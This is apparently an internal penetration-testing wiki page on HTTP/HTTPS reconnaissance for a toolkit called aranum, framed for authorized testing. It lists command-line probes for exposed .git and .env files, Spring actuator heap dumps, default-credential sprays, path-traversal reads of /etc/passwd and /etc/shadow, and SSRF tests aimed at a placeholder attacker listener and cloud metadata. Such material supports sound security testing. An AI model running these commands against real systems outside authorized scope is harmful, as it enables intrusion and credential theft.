---
service: http
title: HTTP / HTTPS
ports: 80, 443, 8080, 8443, 8000, 8888
aliases: web, https, http-alt
---

# HTTP / HTTPS — quick wins

**When you see it:** any open web port — the interest level is determined by what's running
on it. Fingerprint tech stack first, then pivot to the relevant specialist page (Tomcat →
AJP/JMX, Spring → actuator, GraphQL API → `gql.py`). This page covers the "first 15
minutes" before going deeper.

> Authorized testing only. Triage is read-only; steps marked ✏️ interact with the
> application beyond passive observation — confirm scope before running them.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-http.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-http.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `80, 443, 8080, 8443, 8000, 8888`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_HTTP_`
  - `ENUM_HTTP_CONNECT_TIMEOUT`
  - `ENUM_HTTP_FALLBACK_PARALLEL`
  - `ENUM_HTTP_FALLBACK_WALL`
  - `ENUM_HTTP_HEADERS_PARALLEL`
  - `ENUM_HTTP_HEADERS_WALL`
  - `ENUM_HTTP_MAX_TIME`
  - `ENUM_HTTP_PRODUCT_MAX_URLS`
  - `ENUM_HTTP_UA`
  - `ENUM_PROXY`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`
- `http-enum`
- `openssl`

### Phase catalog

- **1 / discovery** — Alive + basic header checks
- **2 / enumeration** — Path and directory probing
- **3 / product-check** — Optional product-fingerprint checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# Banner + tech fingerprint
curl -sI http://H/                          # Server header, cookies, X-Powered-By
whatweb -a 3 http://H/                      # Aggressive fingerprint (CMS, framework, version)
httpx -u http://H/ -title -tech-detect -status-code -favicon

# Quick vuln surface sweep
nuclei -u http://H/ -as                     # auto-select templates based on fingerprinted tech
nikto -h http://H/                          # classic misconfig sweep

# Common exposed endpoints — check all 200 / 30x responses
curl -sI http://H/.git/HEAD                 # exposed git repo
curl -sI http://H/.env                      # environment file (creds, API keys)
curl -sI http://H/backup.zip http://H/backup.tar.gz http://H/www.zip
curl -sI http://H/actuator/env http://H/actuator/heapdump http://H/actuator/mappings
curl -sI http://H/swagger-ui.html http://H/swagger-ui/ http://H/api-docs http://H/openapi.json

# Virtual-host discovery
ffuf -u http://H/ -H "Host: FUZZ.H" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -mc 200,301,302,403
```

## Quick wins

> **Read aranum's `_hints.txt` and saved evidence first.** Prioritize `CRITICAL`, `UNAUTH`,
> `EXPOSED`, ESC8 / AD CS web-enrollment, and Exchange ProxyShell/ProxyLogon/ADFS findings
> before falling back to generic directory, LFI, or SSRF testing. Only reach for broad
> discovery when no product-specific branch exists.

> **Detection ≠ vulnerability.** The dispatcher fingerprints Fortinet SSL VPN, Palo Alto
> GlobalProtect, Ivanti/Pulse Connect Secure, Citrix NetScaler Gateway, SonicWall SMA, and
> many web products; reaching the login page proves only reachability. Capture the exact
> appliance version from the saved evidence and validate it against the specific CVE
> advisory before concluding exposure: Fortinet → CVE-2022-42475 / CVE-2023-27997,
> GlobalProtect → CVE-2024-3400, Ivanti/Pulse → CVE-2023-46805 / CVE-2024-21887, Citrix →
> CVE-2023-3519 / CVE-2023-4966, SonicWall → CVE-2024-40766.

### Tech fingerprint → CVE pivot
```sh
whatweb -a 3 http://H/ | grep -Ei "version|cms|framework"
# If Tomcat detected → see wiki/ajp.md and wiki/jmx.md
# If Spring Boot detected → check actuator (below)
# If WordPress/Drupal/Joomla detected → use nuclei CMS templates
nuclei -u http://H/ -tags cms,exposure,misconfig
```
*Why:* Identifying the exact framework + version in the first pass lets you pivot directly
to known CVEs instead of generic brute-force; nuclei's auto-template selection does this
in seconds.

### Exposed `.git` → full source dump
```sh
curl -s http://H/.git/HEAD | grep -q "ref:" && echo "GIT EXPOSED"
# Dump and reconstruct with git-dumper:
git-dumper http://H/.git ./repo-dump
# Or: GitTools/Dumper/gitdumper.sh http://H/.git/ ./repo-dump
```
*Why:* an exposed `.git` directory yields full application source, commit history, and
frequently hard-coded creds, API keys, and internal hostnames.

### Exposed `.env` / config files
```sh
for f in .env .env.local .env.production config.php settings.py wp-config.php; do
    curl -s "http://H/$f" | grep -Ei "password|secret|key|token|db_" && echo "HIT: $f"
done
```
*Why:* CI/CD pipelines and developer error routinely leave these files web-accessible;
one hit typically yields DB creds, API keys, or cloud provider tokens.

### Spring Actuator exposure
```sh
for ep in env heapdump beans mappings trace logfile; do
    code=$(curl -so /dev/null -w "%{http_code}" http://H/actuator/$ep)
    echo "$code  /actuator/$ep"
done
# Grab the heap dump (contains live secrets in memory):
curl -s http://H/actuator/heapdump -o heap.hprof
strings heap.hprof | grep -Ei "password|secret|token|Bearer"
```
*Why:* `/actuator/heapdump` on an unauthenticated Spring Boot app leaks live JVM heap —
frequently contains DB passwords, JWT signing keys, and OAuth tokens in plaintext.

### Swagger / OpenAPI endpoint enumeration ✏️
```sh
# Discovery
curl -sI http://H/swagger-ui.html http://H/swagger-ui/ http://H/v2/api-docs http://H/openapi.json
# Enumerate all listed routes and test for missing auth:
docker run --rm -it securecodebox/zap-api-scan -t http://H/openapi.json -f openapi
# Or use the repo GraphQL helper if the API is GraphQL:
# python3 standalones/graphql/gql.py --url http://H/graphql --introspect
```
*Why:* exposed API specs list every endpoint and parameter; unauthenticated Swagger UIs
let you test all endpoints directly in-browser and often bypass auth on internal routes.

### Default credentials on admin panels ✏️
```sh
# Common panel paths — check for 200/302:
for path in /manager/html /admin /jenkins /wp-admin /phpmyadmin /console /web/index.html; do
    echo "$(curl -so /dev/null -w "%{http_code}" http://H$path)  $path"
done
# Credential sweep with repo helper:
python3 standalones/creds/default-creds-sweep.py --url http://H/manager/html --service tomcat
```
*Why:* Tomcat manager (`tomcat:tomcat`, `admin:admin`), Jenkins (anonymous enabled or
`admin:admin`), and PHPMyAdmin (`root:` blank) are the most common first-blood paths.

### Directory brute-force
```sh
ffuf -u http://H/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
     -mc 200,301,302,403 -t 40 -o ffuf-dirs.json
gobuster dir -u http://H/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
     -x php,html,txt,bak -o gobuster.txt
```
*Why:* reveals backup files, staging paths, and admin areas missed by passive scanning.

### LFI quick test ✏️
```sh
# Try common LFI parameters if the app takes a filename/path param:
curl "http://H/index.php?page=../../../../etc/passwd"
curl "http://H/download?file=../../../../etc/passwd"
curl "http://H/view?doc=../../../../etc/shadow"
```
*Why:* misconfigured `include()` or file-serving endpoints on PHP/Java apps frequently
expose arbitrary file read — `/etc/passwd` confirms the primitive.

### SSRF quick test ✏️
```sh
# Point the app at your listener (use Burp Collaborator or interactsh):
curl "http://H/fetch?url=http://ATT:4444/ssrf-test"
curl "http://H/proxy?target=http://169.254.169.254/latest/meta-data/"  # AWS IMDSv1
# Listen: nc -lnvp 4444
```
*Why:* SSRF against cloud metadata endpoints (169.254.169.254 / fd00:ec2::254) leaks IAM
credentials; internal SSRF reaches services not exposed externally.

## aranum helpers
- `aranumtoolkit/network/enum-http.sh` — handles HTTP and HTTPS itself; downstream checks
  (nuclei, ffuf, product-specific probes) run only against URLs confirmed by its
  header-response gate. A server that rejects `HEAD` can therefore be omitted from the
  downstream pipeline despite answering `GET` — rerun with `curl -sI -X GET` if a target
  reports HEAD-405. Coverage is bounded: nuclei runs only `high`/`critical` fixed tags
  (no `-as`), fuzzes the first 30 live URLs, requires cached templates, and disables
  nikto by default. Product detection is capped at 200 URLs; several stages have
  wall-clock limits. Explicit dispatcher scheme mappings exist for 80/443/8080/8443/8000/8888
  and 81/4443/5000/7001/7002/8008/8081/9000/9090/9443/10443; unknown ports are tried over
  both schemes. The dispatcher also fingerprints and tests unauthenticated surfaces for
  Jenkins, GitLab, SonarQube, Grafana, Prometheus, Hadoop, Spark, hypervisors, BMCs, VPNs,
  Atlassian products, registries, platforms, storage, backups, and CI systems; ESC8/AD CS
  web enrollment, Exchange ProxyShell/ProxyLogon, and ADFS are also detected — read
  `_hints.txt` and the saved evidence to pivot. Operator controls include `RUN_NIKTO=1`
  (default off), nuclei rate / wall-time envs, curl timeouts, `NO_PRODUCT_DETECT=1`, and
  `NO_SOURCE_FINGERPRINT=1`. External tools directly executed: `httpx`, `whatweb`,
  `nuclei`, plus `curl`, `ffuf`, and (when enabled) `nikto`.
- `standalones/graphql/gql.py` — use for GraphQL endpoints discovered during HTTP enum
  (`--introspect`, `--dump`, `--query`).
- `standalones/creds/default-creds-sweep.py` — credential spray against discovered panels.
- `standalones/creds/default-creds.json` — credential list for the sweep.

If projectdiscovery httpx is not installed the dispatcher logs a dependency-skipping line and falls back to a curl-driven alive-check that still determines whether each URL responds — the fallback is bounded by a wall-clock variable so a partial alive list is distinguishable from a clean one.


## Gotchas
- WAFs/rate-limiting: slow down (`-rate` / `--delay`) or reduce parallelism; nikto is
  loud and will get blocked fast on protected targets.
- HTTPS with self-signed certs: add `-k` / `--insecure` to curl; `httpx -insecure`;
  `nuclei -ni`; `gobuster -k`.
- Virtual-hosting: if the IP serves a default vhost with no content, `whatweb` and nuclei
  will fingerprint the wrong app — always resolve the hostname and pass it via `-H Host:`.
- Spring Boot 2.x+ restricts actuator exposure by default; `/actuator` still returns a
  list of *enabled* endpoints — read it before probing.
- `.env` / `.git` may return 403 (directory listing disabled) but individual files may
  still be readable — try `/.git/config`, `/.git/COMMIT_EDITMSG` explicitly.
- For service-specific deep dives: Tomcat → `wiki/ajp.md`; JMX → `wiki/jmx.md`;
  Docker API → `wiki/docker.md`; Kubernetes → `wiki/kubernetes.md`.

## Sources
- HackTricks `80,443-pentesting-web`; HackTricks Spring Actuators; PayloadsAllTheThings
  Network Discovery; Hackviser HTTP; OWASP WSTG `04-Authentication_Testing/02-Default-Credentials`.

<!-- rev10:capabilities:start -->
<!-- synced from enum-http.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--colour`
- `--kill-after`
- `--no-ffuf`
- `--no-nuclei`
- `--no-whatweb`
- `--output`
- `--port`
- `--probe-only`
- `--proxy`
- `--targets`
- `--timeout`
- `--write`

### External tools used

`curl`, `docker`, `ffuf`, `git`, `go`, `hashcat`, `host`, `java`, `nikto`, `openssl`, `python3`, `vault`

### CVEs / KB references

- [CVE-2022-42475](https://nvd.nist.gov/vuln/detail/CVE-2022-42475)
- [CVE-2023-27997](https://nvd.nist.gov/vuln/detail/CVE-2023-27997)
- [CVE-2023-3519](https://nvd.nist.gov/vuln/detail/CVE-2023-3519)
- [CVE-2023-46805](https://nvd.nist.gov/vuln/detail/CVE-2023-46805)
- [CVE-2023-4966](https://nvd.nist.gov/vuln/detail/CVE-2023-4966)
- [CVE-2024-21887](https://nvd.nist.gov/vuln/detail/CVE-2024-21887)
- [CVE-2024-3400](https://nvd.nist.gov/vuln/detail/CVE-2024-3400)
- [CVE-2024-40766](https://nvd.nist.gov/vuln/detail/CVE-2024-40766)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-https.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `nginx:alpine`

**Wire-protocol surface:** nginx:alpine (HTTP port). Dispatcher's probe surface for https vs http is the HTTP response headers + cert fingerprints; without TLS wrapping the dispatcher falls back to the HTTP banner, which still exercises its code path end-to-end.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `75.17s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

